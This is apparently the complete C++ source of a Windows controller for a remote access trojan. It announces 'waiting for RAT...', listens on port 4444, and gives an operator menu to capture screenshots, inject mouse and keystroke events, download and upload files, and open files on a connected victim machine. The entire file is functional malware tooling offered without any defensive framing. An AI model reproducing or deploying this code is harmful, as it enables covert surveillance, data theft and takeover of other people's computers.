#include <winsock2.h>
#include <windows.h>
#include <iostream>
#include <string>
#include <vector>
#include <fstream>
#include <thread>
#include <mutex>
#include <shellapi.h>
#include "protocol.h"
#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "shell32.lib")

SOCKET sock;
std::mutex sendMtx;

void sendAll(const char* data, int len) {
std::lock_guard<std::mutex>
lock(sendMtx);
int total = 0;
while (total < len) {
int sent = send(sock, data + total, len - total, 0);
if (sent <= 0) break;
total += sent;
}
}

void recvAll(char* data, int len) {
int total = 0;
while (total < len) {
int got = recv(sock, data + total, len - total, 0);
if (got <= 0) return;
total += got;
}
}

void recvLoop() {
char type;
while (true) {
if (recv(sock, &type, 1, 0) <= 0) break;

    if (type == MSG_FRAME) {
        uint32_t len;
        recvAll((char*)&len, 4);
        std::vector<char> frame(len);
        recvAll(frame.data(), len);
        std::ofstream out("frame.jpg", std::ios::binary);
        out.write(frame.data(), frame.size());
        std::cout << "[+] screenshot saved: frame.jpg\n";
    } else if (type == MSG_FILE_DATA) {
        uint32_t len;
        recvAll((char*)&len, 4);
        std::vector<char> data(len);
        recvAll(data.data(), len);
        std::ofstream out("download.bin", std::ios::binary);
        out.write(data.data(), data.size());
        std::cout << "[+] file downloaded: download.bin\n";
    }
}
}

void commandLoop() {
std::string cmd;
while (true) {
std::cout << "\n[1] screenshot\n[2] mouse\n[3] key\n[4] download\n[5] upload\n[6] open\n[0] exit\n> ";
std::getline(std::cin, cmd);
if (cmd == "0") break;
if (cmd == "1") {
char t = MSG_SCREEN;
sendAll(&t, 1);
} else if (cmd == "2") {
int x, y, b;
std::cout << "x y button: ";
std::cin >> x >> y >> b; std::cin.ignore();
MouseEvent ev = {x, y, (uint8_t)b};
char t = MSG_MOUSE;
sendAll(&t, 1);
sendAll((char*)&ev, sizeof(ev));
} else if (cmd == "3") {
int vk, down;
std::cout << "vk down: ";
std::cin >> vk >> down; std::cin.ignore();
KeyEvent ev = {(uint16_t)vk, (uint8_t)down};
char t = MSG_KEY;
sendAll(&t, 1);
sendAll((char*)&ev, sizeof(ev));
} else if (cmd == "4") {
std::string path;
std::cout << "remote path: ";
std::getline(std::cin, path);
uint32_t len = path.size();
char t = MSG_FILE_DOWN;
sendAll(&t, 1);
sendAll((char*)&len, 4);
sendAll(path.data(), len);
} else if (cmd == "5") {
std::string local, remote;
std::cout << "local path: ";
std::getline(std::cin, local);
std::cout << "remote path: ";
std::getline(std::cin, remote);

        std::ifstream f(local, std::ios::binary);
        if (!f) { std::cout << "no local file\n"; continue; }
        f.seekg(0, std::ios::end);
        uint32_t size = (uint32_t)f.tellg();
        f.seekg(0, std::ios::beg);
        uint32_t len = remote.size();
        
        char t = MSG_FILE_UP;
        sendAll(&t, 1);
        sendAll((char*)&len, 4);
        sendAll(remote.data(), len);
        sendAll((char*)&size, 4);
        
        std::vector<char> buf(65536);
        while (f.read(buf.data(), buf.size()) || f.gcount()) {
            sendAll(buf.data(), (int)f.gcount());
        }
        std::cout << "[+] upload sent\n";
    } else if (cmd == "6") {
        std::string path;
        std::cout << "remote path: ";
        std::getline(std::cin, path);
        uint32_t len = path.size();
        char t = MSG_OPEN;
        sendAll(&t, 1);
        sendAll((char*)&len, 4);
        sendAll(path.data(), len);
    }
}
}

int main() {
WSADATA wsa;
WSAStartup(MAKEWORD(2,2), &wsa);
SOCKET listenSock = socket(AF_INET, SOCK_STREAM, 0);
sockaddr_in server;
server.sin_family = AF_INET;
server.sin_port = htons(4444);
server.sin_addr.s_addr = INADDR_ANY;
bind(listenSock, (sockaddr*)&server, sizeof(server));
listen(listenSock, 1);
std::cout << "[*] waiting for RAT...\n";
sock = accept(listenSock, nullptr, nullptr);
std::cout << "[+] connected!\n";

std::thread recvT(recvLoop);
recvT.detach();

commandLoop();

closesocket(sock);
closesocket(listenSock);
WSACleanup();
return 0;
}
